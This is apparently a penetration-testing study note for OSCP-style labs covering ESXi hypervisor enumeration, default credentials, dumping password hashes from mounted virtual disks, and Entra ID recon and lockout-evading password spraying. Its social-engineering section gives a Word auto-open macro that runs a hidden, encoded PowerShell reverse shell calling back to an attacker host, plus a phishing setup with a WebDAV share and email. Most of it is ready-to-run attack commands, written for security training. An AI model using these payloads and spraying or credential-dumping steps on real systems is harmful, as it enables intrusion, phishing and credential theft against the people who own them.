---
title: Additional lab topics
description: Out of scope for the core OSCP exam, but common on real engagements and
  lab tracks.
tags:
  - oscp
  - reference
---

# Additional lab topics

[[README#Practice exam workflow|Practice methodology]] · [[OSCP/Reference/00-Reference-Index|Reference index]]

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options. This collection includes general lab material; inclusion does not establish exam permission. See [[README#Exam rules|exam rules]].

## Virtualization & hypervisor attacks

> Research section covering lateral movement from guest VMs to ESXi hypervisor management interfaces via network misconfiguration — relevant to flat/poorly segmented networks.

### ESXi management interface ports

| Port | Service                          |
|------|----------------------------------|
| 443  | vSphere Web Client / HTTPS API   |
| 902  | VMware ESXi (VMRC / datastore)   |
| 5989 | CIM (WBEM / hardware monitoring) |
| 8080 | vSphere SDK / HTTP API           |
| 9080 | io-tunneld (older ESXi)          |

### Reachability check from guest VM

```bash
# Identify ESXi host IP (often the default gateway of the VM segment)
ip route    # show routes and default gateway
ip neigh    # show ARP neighbor table

# Port check against ESXi management interface
for port in 443 902 5989 8080; do                                                                                      # loop through ESXi management ports
    timeout 1 bash -c "</dev/tcp/<ESXi_IP>/$port" 2>/dev/null && echo "Port $port OPEN" || echo "Port $port closed"    # test one TCP port
done                                                                                                                   # finish port checks

nc -zv <ESXi_IP> 443 902 5989 8080             # check ESXi management ports
nmap -sT -p 443,902,5989,8080 <ESXi_IP> -Pn    # scan ESXi management ports
```

### ESXi fingerprinting

```bash
# Confirm ESXi via HTTP headers / banner
curl -k -I https://<ESXi_IP>/     # fetch HTTPS headers
curl -k https://<ESXi_IP>/ui/     # vSphere HTML5 UI
curl -k https://<ESXi_IP>/sdk/    # vSphere SDK endpoint

# CIM/WBEM enumeration (port 5989)
curl -k https://<ESXi_IP>:5989/    # probe CIM/WBEM endpoint

# Version disclosure
curl -sk https://<ESXi_IP>/host/environ    # check ESXi environment disclosure
```

### vCenter discovery

```bash
# vCenter is often on a separate management network — look for:
# - Different IP from ESXi host
# - Port 443 with vCenter-specific paths

curl -k https://<TARGET>/ui/                # probe vSphere Client
curl -k https://<TARGET>/vsphere-client/    # probe legacy Flash client
curl -k https://<TARGET>/rest/              # probe vSphere REST API
curl -k https://<TARGET>/sdk/               # probe SOAP API

# Enumerate via DNS
dig vcenter.<DOMAIN>                     # resolve common vCenter hostname
dig @<DNS_IP> _vlso._tcp.<DOMAIN> SRV    # query vCenter lookup service SRV
```

### ESXi default credentials

```text
root:(blank)
root:vmware
root:password
root:Admin@123
dcui:(blank)
```

### ESXi authentication (if creds obtained)

```bash
# Login via API
curl -k -u 'root:<PASSWORD>' https://<ESXi_IP>/sdk/    # authenticate to ESXi SOAP API

# PowerCLI (Windows)
Connect-VIServer -Server <ESXi_IP> -User root -Password <PASSWORD>    # connect PowerCLI to ESXi
Get-VM                                                                # list virtual machines
Get-Datastore                                                         # list datastores
```

### VMDK exposure

```bash
# If datastore is accessible (port 902 or NFS/CIFS shares exposed)
# List datastores via API
curl -k -u 'root:<PASSWORD>' https://<ESXi_IP>/sdk/ --data '<SOAP_ENVELOPE>'    # send SOAP request to ESXi

# Mount VMDK locally for offline analysis
# On Linux (vmware-vdiskmanager or qemu-nbd):
sudo modprobe nbd                                   # load network block device module
sudo qemu-nbd -r -c /dev/nbd0 /path/to/disk.vmdk    # attach VMDK read-only
sudo mount /dev/nbd0p1 /mnt/vmdk                    # mount VMDK partition

# Extract credential files from Windows VMDK
ls /mnt/vmdk/Windows/System32/config/                                    # SAM, SYSTEM, SECURITY
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL    # dump hashes from mounted hives
```

### Blast RADIUS assessment

```bash
# From ESXi access — enumerate all VMs
# Via esxcli (if SSH enabled on ESXi)
ssh root@<ESXi_IP>                     # SSH to ESXi host
esxcli vm process list                 # list running VMs
esxcli storage filesystem list         # list ESXi filesystems
vim-cmd vmsvc/getallvms                # list registered VMs
vim-cmd vmsvc/power.getstate <VMID>    # check VM power state

# Snapshot enumeration (may contain credential material)
vim-cmd vmsvc/snapshot.get <VMID>                 # list VM snapshots
find /vmfs/volumes/ -name "*.vmem" 2>/dev/null    # VM memory snapshots
find /vmfs/volumes/ -name "*.vmsn" 2>/dev/null    # VM suspend files
```

### ESXi network misconfiguration context

```bash
# On guest VM — check if management VLAN is reachable
# Signs of flat network: ESXi mgmt IP is in same /24 as guest VM
# or gateway IP responds on port 443/902

# Test from guest VM
traceroute <ESXi_IP>       # check hop distance to ESXi
arp -n | grep <ESXi_IP>    # check local ARP visibility

# If ESXi is directly adjacent (1 hop), network is likely flat/unsegmented
```

---

## Social engineering tools

### Microsoft Office Word macro (phishing)

```vba
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim Str As String
    ' Paste base64-encoded powershell payload split into 50-char chunks:
    Str = Str + "powershell.exe -nop -w hidden -e JABjAGwAaQBlAG4Ad"
    ' ...
    CreateObject("Wscript.Shell").Run Str
End Sub
```

```bash
# Encode payload (pwsh)
$Text = '$client = New-Object System.Net.Sockets.TCPClient("<LHOST>",<LPORT>);...'    # define PowerShell payload
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)                              # convert payload to UTF-16LE bytes
[Convert]::ToBase64String($Bytes)                                                     # base64 encode payload
```

### Windows library files (WebDAV phishing)

```bash
pip3 install wsgidav                                                         # install WebDAV server
wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /PATH/TO/webdav/    # host anonymous WebDAV share
```

```xml
<!-- config.Library-ms -->
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<searchConnectorDescriptionList>
<searchConnectorDescription>
<simpleLocation><url>http://<LHOST></url></simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```

```bash
# Send phishing email with attachment
swaks --server <RHOST> -t <EMAIL> --from <EMAIL> --header "Subject: Staging Script" --body <FILE>.txt --attach @<FILE> --suppress-data -ap    # send test email with attachment
```

## Azure / Entra ID (cloud identity)

Out of scope for the core OSCP exam, but common on real engagements and lab tracks. Confirm cloud assets are in scope before touching them.

### Identity models

|                | Entra ID (formerly Azure AD) | On-Prem AD DS       | Entra Domain Services |
|----------------|------------------------------|---------------------|-----------------------|
| Protocol       | HTTPS                        | LDAP                | LDAP                  |
| Auth           | OIDC / OAuth2 / SAML         | Kerberos / NTLMv2   | Kerberos / NTLMv2     |
| Structure      | Flat (no domains/forests)    | Domains and forests | Single domain         |
| Access control | Groups + scopes              | Groups + ACLs       | Groups + ACLs         |

Entra ID does not natively do Kerberos (uses federation instead); on-prem AD DS cannot do OAuth2/OIDC without integration.

### Recon with AADInternals (PowerShell)

```powershell
Invoke-AADIntReconAsOutsider -DomainName <DOMAIN> | Format-Table                      # unauthenticated tenant recon (does the domain/tenant exist, is it federated)
Get-Content .\users.txt | Invoke-AADIntUserEnumerationAsOutsider -UserName            # validate which usernames exist in the tenant
```

### Password spraying (lockout-aware)

Test one password across many users, then wait before the next — rotate source IPs to dodge Entra Smart Lockout.

```bash
trevorspray --recon <DOMAIN>                                                   # build an execution plan for the tenant
trevorspray -u emails.txt -p '<PASSWORD>' --delay 60 --jitter 20 --lockout-delay 60    # spray one password with delay/jitter and IP rotation
# Spray365 (https://github.com/MarkoH17/Spray365) is an alternative with its own plan/execute model
```

### Tokens (OIDC/OAuth2)

- Login flows through MSOL (Microsoft Online Services Login); a JWT (usually starts `ey...`, three dot-separated parts: header.body.signature) is returned.
- The bearer token holds an **Access Token** (~1 hour, 3600s) and a **Primary Refresh Token (PRT)**. Steal the PRT and you can mint fresh access tokens for prolonged access.

### Instance metadata service (IMDS)

Every cloud provider exposes a link-local metadata endpoint — a prime SSRF target (Capital One).

```bash
curl -H "Metadata:true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"    # read VM metadata and identity tokens
az login -i                                                                                  # log in to Azure CLI using the VM's managed identity
```
